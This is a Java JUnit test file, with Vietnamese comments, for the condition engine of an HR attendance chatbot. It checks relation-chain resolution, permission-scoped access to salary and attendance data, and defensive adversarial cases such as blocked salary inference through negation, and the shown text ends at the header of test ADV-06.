package com.attendance.module.chatbot.engine;

import com.attendance.enums.AttendanceStatus;
import com.attendance.module.attendance.model.Attendance;
import com.attendance.module.attendance.repository.AttendanceCorrectionRepository;
import com.attendance.module.attendance.repository.AttendanceRepository;
import com.attendance.module.auth.model.Branch;
import com.attendance.module.auth.model.Department;
import com.attendance.module.auth.model.User;
import com.attendance.module.auth.repository.BranchRepository;
import com.attendance.module.auth.repository.DepartmentRepository;
import com.attendance.module.auth.repository.UserRepository;
import com.attendance.module.auth.service.AuthenticatedUserService;
import com.attendance.module.auth.service.DataScopeService;
import com.attendance.module.chatbot.context.BusinessDomain;
import com.attendance.module.chatbot.dto.ChatRequest;
import com.attendance.module.chatbot.dto.ChatResponse;
import com.attendance.module.chatbot.engine.compiler.SemanticConditionCompiler;
import com.attendance.module.chatbot.engine.evaluator.AttributeDataProvider;
import com.attendance.module.chatbot.engine.evaluator.ConditionTreeEvaluator;
import com.attendance.module.chatbot.engine.executor.QueryPlanExecutor;
import com.attendance.module.chatbot.engine.subject.*;
import com.attendance.module.chatbot.engine.relation.*;
import com.attendance.module.chatbot.engine.temporal.*;
import com.attendance.module.chatbot.engine.logic.*;
import com.attendance.module.chatbot.engine.ast.*;
import com.attendance.module.chatbot.engine.security.*;
import com.attendance.module.chatbot.engine.relation.SubjectPipelineResolver;
import com.attendance.module.chatbot.service.InquiryContextFactory;
import com.attendance.module.chatbot.service.PolicyChatService;
import com.attendance.module.chatbot.service.PolicyEmbeddingService;
import com.attendance.module.chatbot.service.SecurityPrivacyInterceptor;
import com.attendance.module.chatbot.service.UserPersonalContextService;
import com.attendance.module.leave.repository.LeaveRequestRepository;
import com.attendance.module.leave.service.AnnualLeaveService;
import com.attendance.module.payroll.repository.ContractSalaryVersionRepository;
import com.attendance.module.schedule.model.Shift;
import com.attendance.module.schedule.model.UserShiftSchedule;
import com.attendance.module.schedule.repository.ShiftRepository;
import com.attendance.module.schedule.repository.UserShiftScheduleRepository;
import com.attendance.module.system.repository.PolicyRepository;
import com.fasterxml.jackson.databind.ObjectMapper;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.mockito.Mockito;

import java.sql.Timestamp;
import java.time.LocalDate;
import java.time.LocalDateTime;
import java.time.LocalTime;
import java.util.*;
import java.util.concurrent.*;
import java.util.regex.Pattern;
import java.util.stream.Collectors;

import static org.junit.jupiter.api.Assertions.*;
import static org.mockito.ArgumentMatchers.*;
import static org.mockito.Mockito.when;

/**
 * Bộ kiểm thử độc lập của Reviewer (theo quy tắc review trong .agent/RULE/README.md):
 * - Nhóm 1 (VC-01 .. VC-08): 8 Test Cases xác minh kịch bản chuẩn (Verification Tests).
 * - Nhóm 2 (ADV-01 .. ADV-08): 8 Test Cases đối kháng vượt kịch bản (Adversarial / Out-of-the-box Tests).
 */
class ReviewerConditionEngineAdversarialTest {

    private UserRepository userRepository;
    private DepartmentRepository departmentRepository;
    private BranchRepository branchRepository;
    private AttendanceRepository attendanceRepository;
    private AttendanceCorrectionRepository attendanceCorrectionRepository;
    private UserShiftScheduleRepository userShiftScheduleRepository;
    private ShiftRepository shiftRepository;
    private AnnualLeaveService annualLeaveService;
    private LeaveRequestRepository leaveRequestRepository;
    private ContractSalaryVersionRepository contractSalaryVersionRepository;
    private DataScopeService dataScopeService;

    private SemanticConditionCompiler compiler;
    private SubjectPipelineResolver resolver;
    private AttributeDataProvider dataProvider;
    private ConditionTreeEvaluator evaluator;
    private QueryPlanExecutor executor;

    private Branch hqBranch;
    private Department techDept;
    private Department hrDept;
    private Department unstaffedMgrDept;

    private User directorUser;      // ID 1 - SCOPE_TENANT
    private User managerTech;       // ID 10 - Trưởng phòng Kỹ thuật
    private User userNguyenVanA;    // ID 20 - Nhân viên phòng Kỹ thuật
    private User userTranThiB;      // ID 30 - Nhân viên phòng Kỹ thuật
    private User userLeVanC;        // ID 40 - Nhân viên phòng Nhân sự
    private User userOrphanDept;    // ID 50 - Nhân viên thuộc phòng chưa có Trưởng phòng

    @BeforeEach
    void setUp() {
        userRepository = Mockito.mock(UserRepository.class);
        departmentRepository = Mockito.mock(DepartmentRepository.class);
        branchRepository = Mockito.mock(BranchRepository.class);
        attendanceRepository = Mockito.mock(AttendanceRepository.class);
        attendanceCorrectionRepository = Mockito.mock(AttendanceCorrectionRepository.class);
        userShiftScheduleRepository = Mockito.mock(UserShiftScheduleRepository.class);
        shiftRepository = Mockito.mock(ShiftRepository.class);
        annualLeaveService = Mockito.mock(AnnualLeaveService.class);
        int curYear = LocalDate.now().getYear();
        Mockito.lenient().when(annualLeaveService.balance(10L, curYear))
                .thenReturn(new AnnualLeaveService.Balance(curYear, 12, 0, 0, 0, 0, 12));
        Mockito.lenient().when(annualLeaveService.balance(20L, curYear))
                .thenReturn(new AnnualLeaveService.Balance(curYear, 10, 0, 0, 0, 0, 10));
        Mockito.lenient().when(annualLeaveService.balance(30L, curYear))
                .thenReturn(new AnnualLeaveService.Balance(curYear, 8, 0, 0, 0, 0, 8));
        Mockito.lenient().when(annualLeaveService.balance(40L, curYear))
                .thenReturn(new AnnualLeaveService.Balance(curYear, 0, 0, 0, 0, 0, 0));
        leaveRequestRepository = Mockito.mock(LeaveRequestRepository.class);
        contractSalaryVersionRepository = Mockito.mock(ContractSalaryVersionRepository.class);
        dataScopeService = Mockito.mock(DataScopeService.class);

        hqBranch = Branch.builder().id(100L).branchName("Chi nhánh Hà Nội").build();

        directorUser = User.builder()
                .id(1L)
                .fullName("Phạm Giám Đốc")
                .email("director@congty.com")
                .baseSalary(80_000_000L)
                .branch(hqBranch)
                .build();

        managerTech = User.builder()
                .id(10L)
                .fullName("Hoàng Trưởng Phòng")
                .email("hoang.tp@congty.com")
                .baseSalary(40_000_000L)
                .branch(hqBranch)
                .build();

        techDept = Department.builder()
                .id(1000L)
                .departmentName("Phòng Kỹ thuật")
                .domain("TECH")
                .description("Phòng ban kỹ thuật triển khai trực thuộc Chi nhánh Hà Nội")
                .manager(managerTech)
                .branch(hqBranch)
                .build();
        managerTech.setDepartmentEntity(techDept);
        directorUser.setDepartmentEntity(techDept);

        hrDept = Department.builder()
                .id(2000L)
                .departmentName("Phòng Nhân sự")
                .domain("HR")
                .description("Quản trị nhân lực, chấm công và chế độ phúc lợi")
                .manager(directorUser)
                .branch(hqBranch)
                .build();

        unstaffedMgrDept = Department.builder()
                .id(3000L)
                .departmentName("Phòng Dự Án Mới")
                .manager(null) // Mắt xích quản lý bị khuyết (null)
                .branch(hqBranch)
                .build();

        userNguyenVanA = User.builder()
                .id(20L)
                .fullName("Nguyễn Văn A")
                .email("nguyenvana@congty.com")
                .departmentEntity(techDept)
                .branch(hqBranch)
                .baseSalary(20_000_000L)
                .build();

        userTranThiB = User.builder()
                .id(30L)
                .fullName("Trần Thị B")
                .email("tranthib@congty.com")
                .departmentEntity(techDept)
                .branch(hqBranch)
                .baseSalary(25_000_000L)
                .build();

        userLeVanC = User.builder()
                .id(40L)
                .fullName("Lê Văn C")
                .email("levanc@congty.com")
                .departmentEntity(hrDept)
                .branch(hqBranch)
                .baseSalary(35_000_000L)
                .build();

        userOrphanDept = User.builder()
                .id(50L)
                .fullName("Đặng Cô Đơn")
                .email("codon@congty.com")
                .departmentEntity(unstaffedMgrDept)
                .branch(hqBranch)
                .baseSalary(18_000_000L)
                .build();

        List<User> allUsers = List.of(directorUser, managerTech, userNguyenVanA, userTranThiB, userLeVanC, userOrphanDept);
        when(userRepository.findAll()).thenReturn(allUsers);
        for (User u : allUsers) {
            when(userRepository.findById(u.getId())).thenReturn(Optional.of(u));
        }

        List<Department> allDepts = List.of(techDept, hrDept, unstaffedMgrDept);
        when(departmentRepository.findAll()).thenReturn(allDepts);
        for (Department d : allDepts) {
            when(departmentRepository.findById(d.getId())).thenReturn(Optional.of(d));
        }

        when(branchRepository.findAll()).thenReturn(List.of(hqBranch));
        when(branchRepository.findById(100L)).thenReturn(Optional.of(hqBranch));

        compiler = new SemanticConditionCompiler(
                null,
                null,
                new ObjectMapper(),
                userRepository,
                departmentRepository,
                branchRepository
        );
        resolver = new SubjectPipelineResolver(userRepository, departmentRepository, branchRepository, dataScopeService);
        dataProvider = new AttributeDataProvider(
                userRepository,
                departmentRepository,
                branchRepository,
                attendanceRepository,
                attendanceCorrectionRepository,
                userShiftScheduleRepository,
                shiftRepository,
                annualLeaveService,
                leaveRequestRepository,
                contractSalaryVersionRepository
        );
        evaluator = new ConditionTreeEvaluator(dataProvider, dataScopeService);
        executor = new QueryPlanExecutor(compiler, resolver, evaluator, dataProvider, userRepository, dataScopeService);
    }

    // =========================================================================
    // NHÓM 1: 8 TEST CASES THEO KỊCH BẢN THIẾT KẾ CHUẨN (VERIFICATION TESTS)
    // =========================================================================

    @Test
    @DisplayName("VC-01: Chuỗi 3 quan hệ bắc cầu (NAMED_USER -> MANAGER -> DEPARTMENT -> MEMBERS)")
    void vc01_shouldResolveThreeHopTransitiveRelationChain() {
        String query = "nhân viên trong phòng của quản lý của Nguyễn Văn A";
        StructuredQueryPlan plan = compiler.compile(query, directorUser);

        assertEquals(SeedType.NAMED_USER, plan.subjectPipeline().seed().type());
        assertEquals("Nguyễn Văn A", plan.subjectPipeline().seed().nameFilter());
        assertEquals(
                List.of(RelationOp.MANAGER, RelationOp.DEPARTMENT, RelationOp.MEMBERS),
                plan.subjectPipeline().steps()
        );

        var resolution = resolver.resolve(plan.subjectPipeline(), directorUser);
        // Quản lý của Nguyễn Văn A là Hoàng Trưởng Phòng (10L), thuộc Phòng Kỹ thuật (1000L),
        // thành viên Phòng Kỹ thuật gồm: 1L, 10L, 20L, 30L
        assertEquals(Set.of(1L, 10L, 20L, 30L), resolution.resolvedUserIds());
    }

    @Test
    @DisplayName("VC-02: Cây điều kiện AND xuyên 3 Domain (SCHEDULE ∩ ATTENDANCE ∩ ADJUSTMENT)")
    void vc02_shouldCompileAndEvaluateThreeDomainConjunction() {
        String query = "những ai làm ca sáng, đi muộn và chưa có đơn giải trình";
        StructuredQueryPlan plan = compiler.compile(query, directorUser);

        assertNotNull(plan.conditionTree());
        assertInstanceOf(ConditionNode.LogicalGroupNode.class, plan.conditionTree());
        ConditionNode.LogicalGroupNode group = (ConditionNode.LogicalGroupNode) plan.conditionTree();
        assertEquals(LogicalOp.AND, group.operator());
        assertEquals(3, group.children().size());

        Set<BusinessDomain> domains = group.children().stream()
                .map(c -> ((ConditionNode.AtomicPredicateNode) c).attribute().domain())
                .collect(Collectors.toSet());
        assertEquals(Set.of(BusinessDomain.SCHEDULE, BusinessDomain.ATTENDANCE, BusinessDomain.ADJUSTMENT), domains);

        // Thiết lập dữ liệu thực tế:
        // User 20L (Nguyễn Văn A): Ca sáng + LATE + chưa có đơn giải trình (khớp cả 3)
        // User 30L (Trần Thị B): Ca sáng + ON_TIME + chưa có đơn giải trình (không khớp LATE)
        Shift morningShift = Shift.builder().id(1L).shiftName("Ca sáng").startTime(LocalTime.of(8, 0)).endTime(LocalTime.of(17, 0)).build();
        UserShiftSchedule schedA = UserShiftSchedule.builder().user(userNguyenVanA).shift(morningShift).build();
        UserShiftSchedule schedB = UserShiftSchedule.builder().user(userTranThiB).shift(morningShift).build();

        when(userShiftScheduleRepository.findByUserIdAndScheduleDateOrderByShiftStartTimeAsc(eq(20L), any()))
                .thenReturn(List.of(schedA));
        when(userShiftScheduleRepository.findByUserIdAndScheduleDateOrderByShiftStartTimeAsc(eq(30L), any()))
                .thenReturn(List.of(schedB));

        Attendance attA = Attendance.builder()
                .user(userNguyenVanA)
                .status(AttendanceStatus.LATE)
                .checkInTime(Timestamp.valueOf(LocalDateTime.of(LocalDate.now(), LocalTime.of(8, 30))))
                .build();
        Attendance attB = Attendance.builder()
                .user(userTranThiB)
                .status(AttendanceStatus.ON_TIME)
                .checkInTime(Timestamp.valueOf(LocalDateTime.of(LocalDate.now(), LocalTime.of(7, 55))))
                .build();

        when(attendanceRepository.findByUserIdAndDateOrderByCheckInTimeDesc(eq(20L), any())).thenReturn(List.of(attA));
        when(attendanceRepository.findByUserIdAndDateOrderByCheckInTimeDesc(eq(30L), any())).thenReturn(List.of(attB));
        when(attendanceCorrectionRepository.findByUserIdOrderByCreatedAtDesc(anyLong())).thenReturn(Collections.emptyList());
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);

        var evalResult = evaluator.evaluate(plan.conditionTree(), Set.of(20L, 30L), directorUser);
        assertEquals(Set.of(20L), evalResult.matchingUserIds(), "Chỉ có Nguyễn Văn A (20L) thỏa mãn cả 3 điều kiện");
        assertTrue(evalResult.unauthorizedUserIds().isEmpty());
    }

    @Test
    @DisplayName("VC-03: Cây điều kiện kết hợp OR và NOT xuyên nhiều Domain (PAYROLL ∪ ¬LEAVE)")
    void vc03_shouldEvaluateCompositeOrAndNotCrossDomainTree() {
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);

        // Điều kiện: (BASE_SALARY >= 35_000_000) OR NOT(LEAVE_BALANCE > 0)
        ConditionNode highSalary = ConditionNode.AtomicPredicateNode.gte(AttributeKey.BASE_SALARY, 35_000_000.0);
        ConditionNode hasLeave = ConditionNode.AtomicPredicateNode.gt(AttributeKey.LEAVE_BALANCE, 0.0);
        ConditionNode noLeave = ConditionNode.NotNode.of(hasLeave);
        ConditionNode compositeOrTree = ConditionNode.LogicalGroupNode.or(highSalary, noLeave);

        // Ứng viên: 10L (lương 40tr, phép 12), 20L (lương 20tr, phép 10), 40L (lương 35tr, phép 0)
        var result = evaluator.evaluate(compositeOrTree, Set.of(10L, 20L, 40L), directorUser);
        assertEquals(Set.of(10L, 40L), result.matchingUserIds());
    }

    @Test
    @DisplayName("VC-04: Quyền SCOPE_TENANT (Giám đốc / HR có canAccessUser == true trên toàn công ty) xem được 100% PROTECTED")
    void vc04_shouldAllowFullProtectedAccessForTenantScopeUser() {
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);

        Attendance attB = Attendance.builder()
                .user(userTranThiB)
                .status(AttendanceStatus.ON_TIME)
                .checkInTime(Timestamp.valueOf(LocalDateTime.of(LocalDate.now(), LocalTime.of(8, 2))))
                .build();
        when(attendanceRepository.findByUserIdAndDateOrderByCheckInTimeDesc(eq(30L), any())).thenReturn(List.of(attB));

        StructuredQueryPlan plan = new StructuredQueryPlan(
                "Cho tôi xem mức lương cơ bản, trạng thái chấm công và số ngày phép của Trần Thị B",
                new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "Trần Thị B"), List.of()),
                null,
                List.of(
                        ProjectionClause.ask(AttributeKey.BASE_SALARY),
                        ProjectionClause.ask(AttributeKey.TODAY_CHECKIN_STATUS),
                        ProjectionClause.ask(AttributeKey.LEAVE_BALANCE)
                )
        );

        var execResult = executor.execute(plan, directorUser);
        String answer = execResult.renderedAnswer();

        assertTrue(answer.contains("25.000.000 VNĐ"), "Giám đốc có quyền phải xem được lương cơ bản của Trần Thị B");
        assertTrue(answer.contains("08:02"), "Giám đốc có quyền phải xem được giờ check-in của Trần Thị B");
        assertTrue(answer.contains("8.0 ngày") || answer.contains("8 ngày"), "Giám đốc có quyền phải xem được số ngày phép");
        assertFalse(answer.contains("không có quyền truy cập"), "Không được báo lỗi quyền hạn với SCOPE_TENANT");
    }

    @Test
    @DisplayName("VC-05: Quyền lệch giữa các Domain (Multi-Projection Partial RBAC: có payroll:read nhưng KHÔNG có attendance:read)")
    void vc05_shouldHandlePartialRbacAcrossProjectionsForSameTargetUser() {
        // Người hỏi (userNguyenVanA - 20L) được cấp quyền payroll:read trên Trần Thị B (30L), nhưng KHÔNG có attendance:read
        when(dataScopeService.canAccessUser(eq(30L), eq("payroll:read"))).thenReturn(true);
        when(dataScopeService.canAccessUser(eq(30L), eq("compensation:read"))).thenReturn(false);
        when(dataScopeService.canAccessUser(eq(30L), eq("attendance:read"))).thenReturn(false);
        when(dataScopeService.canAccessUser(eq(30L), eq("timesheet:confirm_dept"))).thenReturn(false);
        when(dataScopeService.canAccessUser(eq(30L), eq("attendance:approve_remote"))).thenReturn(false);

        String query = "Lương cơ bản của Trần Thị B và sáng nay bạn ấy check-in chưa?";
        var execResult = executor.execute(query, userNguyenVanA);
        String answer = execResult.renderedAnswer();

        // 1. Xem được lương cơ bản (25.000.000 VNĐ)
        assertTrue(answer.contains("25.000.000 VNĐ"), "Phải hiển thị mức lương cơ bản vì có quyền payroll:read");
        // 2. Bị chặn phần chấm công
        assertTrue(answer.contains("không có quyền truy cập dữ liệu riêng tư"), "Phải chặn phần chấm công vì thiếu quyền attendance:read");
        // 3. Hiển thị đầy đủ danh bạ công vụ PUBLIC
        assertTrue(answer.contains("Trần Thị B"));
        assertTrue(answer.contains("tranthib@congty.com"));
        assertTrue(answer.contains("Phòng Kỹ thuật"));
    }

    @Test
    @DisplayName("VC-06: Người hỏi chỉ có SCOPE_SELF hỏi thông tin PROTECTED của người khác -> Chặn PROTECTED, trả về PUBLIC")
    void vc06_shouldBlockProtectedAndReturnPublicDirectoryWhenScopeSelfOnly() {
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(false);

        StructuredQueryPlan plan = new StructuredQueryPlan(
                "Hôm nay Lê Văn C chấm công lúc mấy giờ?",
                new SubjectPipeline(new SeedSpec(SeedType.NAMED_USER, "Lê Văn C"), List.of()),
                null,
                List.of(ProjectionClause.ask(AttributeKey.CHECKIN_TIME))
        );

        var result = executor.execute(plan, userNguyenVanA);
        String answer = result.renderedAnswer();

        assertTrue(answer.contains("không có quyền truy cập dữ liệu riêng tư"));
        assertTrue(answer.contains("Lê Văn C"));
        assertTrue(answer.contains("levanc@congty.com"));
        assertTrue(answer.contains("Phòng Nhân sự"));
    }

    @Test
    @DisplayName("VC-07: QueryOp.VERIFY đối chiếu đúng/sai trên mức lương cơ bản (20 triệu khớp vs 35 triệu lệch) và định dạng 20.000.000 VNĐ")
    void vc07_shouldVerifyBaseSalaryMatchAndMismatchWithStandardCurrencyFormat() {
        // Trường hợp 1: Khớp (20 triệu == 20.000.000 VNĐ)
        var matchResult = executor.execute("Mức lương cơ bản của tôi là 20 triệu đúng không?", userNguyenVanA);
        assertTrue(matchResult.renderedAnswer().contains("Chính xác bạn nhé!"));
        assertTrue(matchResult.renderedAnswer().contains("20.000.000 VNĐ"));

        // Trường hợp 2: Lệch (khẳng định 35 triệu nhưng thực tế 20 triệu)
        var mismatchResult = executor.execute("Mức lương cơ bản của tôi là 35 triệu phải không?", userNguyenVanA);
        assertTrue(mismatchResult.renderedAnswer().contains("Thông tin chưa chính xác bạn nhé!"));
        assertTrue(mismatchResult.renderedAnswer().contains("20.000.000 VNĐ"));
        assertTrue(mismatchResult.renderedAnswer().contains("35.000.000 VNĐ"));
    }

    @Test
    @DisplayName("VC-08: Tích hợp đầu-cuối qua PolicyChatService.chat(...) với truy vấn đa quan hệ & lọc điều kiện")
    void vc08_shouldExecuteEndToEndThroughPolicyChatService() {
        AuthenticatedUserService authService = Mockito.mock(AuthenticatedUserService.class);
        when(authService.getCurrentUser()).thenReturn(directorUser);
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(true);

        PolicyEmbeddingService embeddingService = Mockito.mock(PolicyEmbeddingService.class);
        PolicyRepository policyRepository = Mockito.mock(PolicyRepository.class);
        UserPersonalContextService personalContextService = new UserPersonalContextService(attendanceRepository, annualLeaveService);
        InquiryContextFactory contextFactory = new InquiryContextFactory(
                dataScopeService,
                userShiftScheduleRepository,
                attendanceRepository,
                annualLeaveService,
                leaveRequestRepository,
                userRepository,
                null,
                new SecurityPrivacyInterceptor(),
                contractSalaryVersionRepository
        );

        PolicyChatService chatService = new PolicyChatService(
                embeddingService,
                null, // Offline mode -> uses QueryPlanExecutor renderedAnswer for relational/filter queries
                policyRepository,
                authService,
                personalContextService,
                contextFactory,
                Collections.emptyList(),
                new SecurityPrivacyInterceptor(),
                executor
        );

        ChatRequest request = new ChatRequest();
        request.setMessage("Danh sách nhân viên trong phòng của quản lý của Nguyễn Văn A");

        ChatResponse response = chatService.chat(request);
        assertNotNull(response);
        assertFalse(response.isFallback());
        assertTrue(response.getReply().contains("Hoàng Trưởng Phòng"));
        assertTrue(response.getReply().contains("Nguyễn Văn A"));
        assertTrue(response.getReply().contains("Trần Thị B"));
    }

    // =========================================================================
    // NHÓM 2: 8 TEST CASES ĐỐI KHÁNG VƯỢT KỊCH BẢN (ADVERSARIAL TESTS)
    // =========================================================================

    @Test
    @DisplayName("ADV-01 (Inference Attack via NotNode): Kẻ tấn công dùng phủ định NOT(BASE_SALARY > 30tr) để suy luận gián tiếp lương")
    void adv01_shouldPreventUnauthorizedInferenceAttackViaNotNode() {
        // userNguyenVanA (20L) chỉ có quyền trên chính mình (20L), KHÔNG có quyền payroll:read trên 10L, 30L, 40L
        when(dataScopeService.canAccessUser(anyLong(), anyString())).thenReturn(false);

        ConditionNode highSalary = ConditionNode.AtomicPredicateNode.gt(AttributeKey.BASE_SALARY, 30_000_000.0);
        ConditionNode notHighSalary = ConditionNode.NotNode.of(highSalary);
        // Thậm chí lồng Double Negation NOT(NOT(BASE_SALARY > 30tr)) hoặc NOT trong AND
        ConditionNode doubleNegation = ConditionNode.NotNode.of(notHighSalary);

        Set<Long> deptCandidates = Set.of(10L, 20L, 30L, 40L);

        // Kiểm tra 1: NOT(BASE_SALARY > 30tr)
        var res1 = evaluator.evaluate(notHighSalary, deptCandidates, userNguyenVanA);
        // Chỉ 20L (bản thân, lương 20tr <= 30tr) được phép xuất hiện trong matchingUserIds.
        // Tuyệt đối 10L, 30L, 40L KHÔNG ĐƯỢC lọt vào matchingUserIds!
        assertEquals(Set.of(20L), res1.matchingUserIds(), "Kẻ tấn công chỉ được thấy bản thân (20L), cấm lộ 30L qua phép phủ định");
        assertEquals(Set.of(10L, 30L, 40L), res1.unauthorizedUserIds(), "Toàn bộ 10L, 30L, 40L phải bị đưa vào unauthorizedUserIds");
        assertTrue(Collections.disjoint(res1.matchingUserIds(), res1.unauthorizedUserIds()),
                "matchingUserIds và unauthorizedUserIds phải rời nhau tuyệt đối!");

        // Kiểm tra 2: NOT(NOT(BASE_SALARY > 30tr))
        var res2 = evaluator.evaluate(doubleNegation, deptCandidates, userNguyenVanA);
        assertTrue(res2.matchingUserIds().isEmpty(), "Double negation không được làm rò rỉ 10L và 40L (những người lương > 30tr)");
        assertEquals(Set.of(10L, 30L, 40L), res2.unauthorizedUserIds());
    }

    @Test
    @DisplayName("ADV-02 (Chain Overflow >5 Hops): Chuỗi 8 bước nhảy quan hệ liên tiếp tự động cắt an toàn ở MAX_HOPS = 5")
    void adv02_shouldSafelyTruncateExcessiveRelationChainAtMaxHops() {
        List<RelationOp> eightHops = List.of(
                RelationOp.MANAGER,
                RelationOp.DEPARTMENT,
                RelationOp.BRANCH,
                RelationOp.DEPARTMENTS,
                RelationOp.MEMBERS,
                RelationOp.COLLEAGUES,
                RelationOp.MANAGER,
                RelationOp.SUBORDINATES
        );

        SubjectPipeline pipeline = new SubjectPipeline(
                new SeedSpec(SeedType.NAMED_USER, "Nguyễn Văn A"),
                eightHops
        );

        assertEquals(SubjectPipeline.MAX_HOPS, pipeline.steps().size(), "SubjectPipeline phải cắt cứng ở MAX_HOPS = 5");
        assertEquals(
                List.of(
                        RelationOp.MANAGER,
                        RelationOp.DEPARTMENT,
                        RelationOp.BRANCH,
                        RelationOp.DEPARTMENTS,
                        RelationOp.MEMBERS
                ),
                pipeline.steps()
        );

        var resolved = assertDoesNotThrow(() -> resolver.resolve(pipeline, directorUser));
        assertNotNull(resolved);
        // Sau 5 bước (MANAGER -> DEPARTMENT -> BRANCH -> DEPARTMENTS -> MEMBERS):
        // Tất cả các nhân viên thuộc các phòng ban trong Chi nhánh Hà Nội đều được tìm thấy an toàn
        assertFalse(resolved.resolvedUserIds().isEmpty());
    }

    @Test
    @DisplayName("ADV-03 (Broken Middle Link in Relation Chain): Mắt xích quản lý ở giữa bị null -> Kết thúc sớm an toàn, trả về tập rỗng")
    void adv03_shouldTerminateCleanlyWhenMiddleRelationLinkIsNull() {
        // userOrphanDept (50L) thuộc Phòng Dự Án Mới (unstaffedMgrDept) chưa bổ nhiệm Trưởng phòng (manager == null)
        // Hỏi: "đồng nghiệp của trưởng phòng của Đặng Cô Đơn" -> [MANAGER, COLLEAGUES]
        SubjectPipeline brokenPipeline = new SubjectPipeline(
                new SeedSpec(SeedType.NAMED_USER, "Đặng Cô Đơn"),
                List.of(RelationOp.MANAGER, RelationOp.COLLEAGUES)
        );

        var resolution = assertDoesNotThrow(() -> resolver.resolve(brokenPipeline, directorUser));
        assertNotNull(resolution);
        assertTrue(resolution.finalEntities().isEmpty(), "Khi mắt xích MANAGER trả về rỗng, chuỗi phải dừng sớm và trả về tập rỗng");
        assertTrue(resolution.resolvedUserIds().isEmpty());

        StructuredQueryPlan plan = new StructuredQueryPlan(
                "Danh sách đồng nghiệp của trưởng phòng của Đặng Cô Đơn",
                brokenPipeline,
                null,
                List.of(ProjectionClause.list(AttributeKey.USER_FULL_NAME))
        );
        var execResult = assertDoesNotThrow(() -> executor.execute(plan, directorUser));
        assertNotNull(execResult.renderedAnswer());
        assertTrue(execResult.matchingUserIds().isEmpty());
    }

    @Test
    @DisplayName("ADV-04 (Distractor Numbers & Chat Slang): Số tầng/phòng/khu gây nhiễu không làm lệch điều kiện lương & số lần đi muộn")
    void adv04_shouldIgnoreDistractorFloorNumbersInMultiConditionQuery() {
        // Câu hỏi chứa số gây nhiễu "ở tầng 3" ở cả 2 trật tự mệnh đề
        String query1 = "ở tầng 3 phòng Kỹ thuật có ai lương trên 15 triệu mà tháng này đi muộn hơn 2 lần không";
        StructuredQueryPlan plan1 = compiler.compile(query1, directorUser);

        assertNotNull(plan1.conditionTree());
        assertInstanceOf(ConditionNode.LogicalGroupNode.class, plan1.conditionTree());
        ConditionNode.LogicalGroupNode group1 = (ConditionNode.LogicalGroupNode) plan1.conditionTree();

        Map<AttributeKey, Object> extractedTargets1 = group1.children().stream()
                .filter(c -> c instanceof ConditionNode.AtomicPredicateNode)
                .map(c -> (ConditionNode.AtomicPredicateNode) c)
                .collect(Collectors.toMap(ConditionNode.AtomicPredicateNode::attribute, ConditionNode.AtomicPredicateNode::targetValue));

        assertEquals(15_000_000.0, (Double) extractedTargets1.get(AttributeKey.BASE_SALARY), 0.01,
                "Không được nhầm số 3 (tầng 3) vào mức lương 15 triệu");
        assertEquals(2.0, (Double) extractedTargets1.get(AttributeKey.MONTHLY_LATE_COUNT), 0.01,
                "Không được nhầm số 3 (tầng 3) vào số lần đi muộn 2 lần");

        // Đảo thứ tự: đưa mệnh đề đi muộn lên ngay sau cụm gây nhiễu "ở tầng 3 khu B2"
        String query2 = "ở tầng 3 khu B2 phòng Kỹ thuật có ai tháng này đi muộn hơn 2 lần và còn trên 5 ngày phép";
        StructuredQueryPlan plan2 = compiler.compile(query2, directorUser);
        assertNotNull(plan2.conditionTree());
        ConditionNode.LogicalGroupNode group2 = (ConditionNode.LogicalGroupNode) plan2.conditionTree();

        Map<AttributeKey, Object> extractedTargets2 = group2.children().stream()
                .filter(c -> c instanceof ConditionNode.AtomicPredicateNode)
                .map(c -> (ConditionNode.AtomicPredicateNode) c)
                .collect(Collectors.toMap(ConditionNode.AtomicPredicateNode::attribute, ConditionNode.AtomicPredicateNode::targetValue));

        assertEquals(2.0, (Double) extractedTargets2.get(AttributeKey.MONTHLY_LATE_COUNT), 0.01,
                "Khi 'tầng 3 khu B2' đứng ngay trước mệnh đề đi muộn, vẫn phải trích xuất chuẩn 2 lần (không phải 3)");
        assertEquals(5.0, (Double) extractedTargets2.get(AttributeKey.LEAVE_BALANCE), 0.01,
                "Phải trích xuất chuẩn 5 ngày phép");
    }

    @Test
    @DisplayName("ADV-05 (Vietnamese Diacritic-Free Lookup): Tìm tên nhân viên và phòng ban viết thường không dấu trong chuỗi quan hệ")
    void adv05_shouldResolveUnaccentedVietnameseEntityAndRelationChain() {
        // Câu hỏi viết thường hoàn toàn không dấu tên thực thể: "nguyen van a" và "phong ky thuat"
        String unaccentedUserQuery = "nhan vien trong phong cua quan ly cua nguyen van a";
        StructuredQueryPlan planUser = compiler.compile(unaccentedUserQuery, directorUser);

        assertEquals(SeedType.NAMED_USER, planUser.subjectPipeline().seed().type());
        assertEquals("Nguyễn Văn A", planUser.subjectPipeline().seed().nameFilter());
        assertEquals(
                List.of(RelationOp.MANAGER, RelationOp.DEPARTMENT, RelationOp.MEMBERS),
                planUser.subjectPipeline().steps(),
                "Dù câu hỏi không dấu vẫn phải tách đúng prefix trước 'nguyen van a' và sinh đủ 3 bước nhảy"
        );

        var resolvedUserChain = resolver.resolve(planUser.subjectPipeline(), directorUser);
        assertEquals(Set.of(1L, 10L, 20L, 30L), resolvedUserChain.resolvedUserIds());

        // Câu hỏi phòng ban không dấu: "quan ly cua phong ky thuat"
        String unaccentedDeptQuery = "quan ly cua phong ky thuat";
        StructuredQueryPlan planDept = compiler.compile(unaccentedDeptQuery, directorUser);
        assertEquals(SeedType.NAMED_DEPARTMENT, planDept.subjectPipeline().seed().type());
        assertEquals("Phòng Kỹ thuật", planDept.subjectPipeline().seed().nameFilter());
        assertTrue(planDept.subjectPipeline().steps().contains(RelationOp.MANAGER));

        var resolvedDeptChain = resolver.resolve(planDept.subjectPipeline(), directorUser);
        assertEquals(Set.of(10L), resolvedDeptChain.resolvedUserIds(), "Trưởng phòng Kỹ thuật là Hoàng Trưởng Phòng (10L)");
    }

    @Test
    @DisplayName("ADV-06 (Rule 9 Strict Compliance): Kiểm tra mọi chế độ xuất câu trả lời (LIST, COUNT, ASK, VERIFY, UNAUTHORIZED) tuyệt đối không lộ ID/Mã NV/Enum")
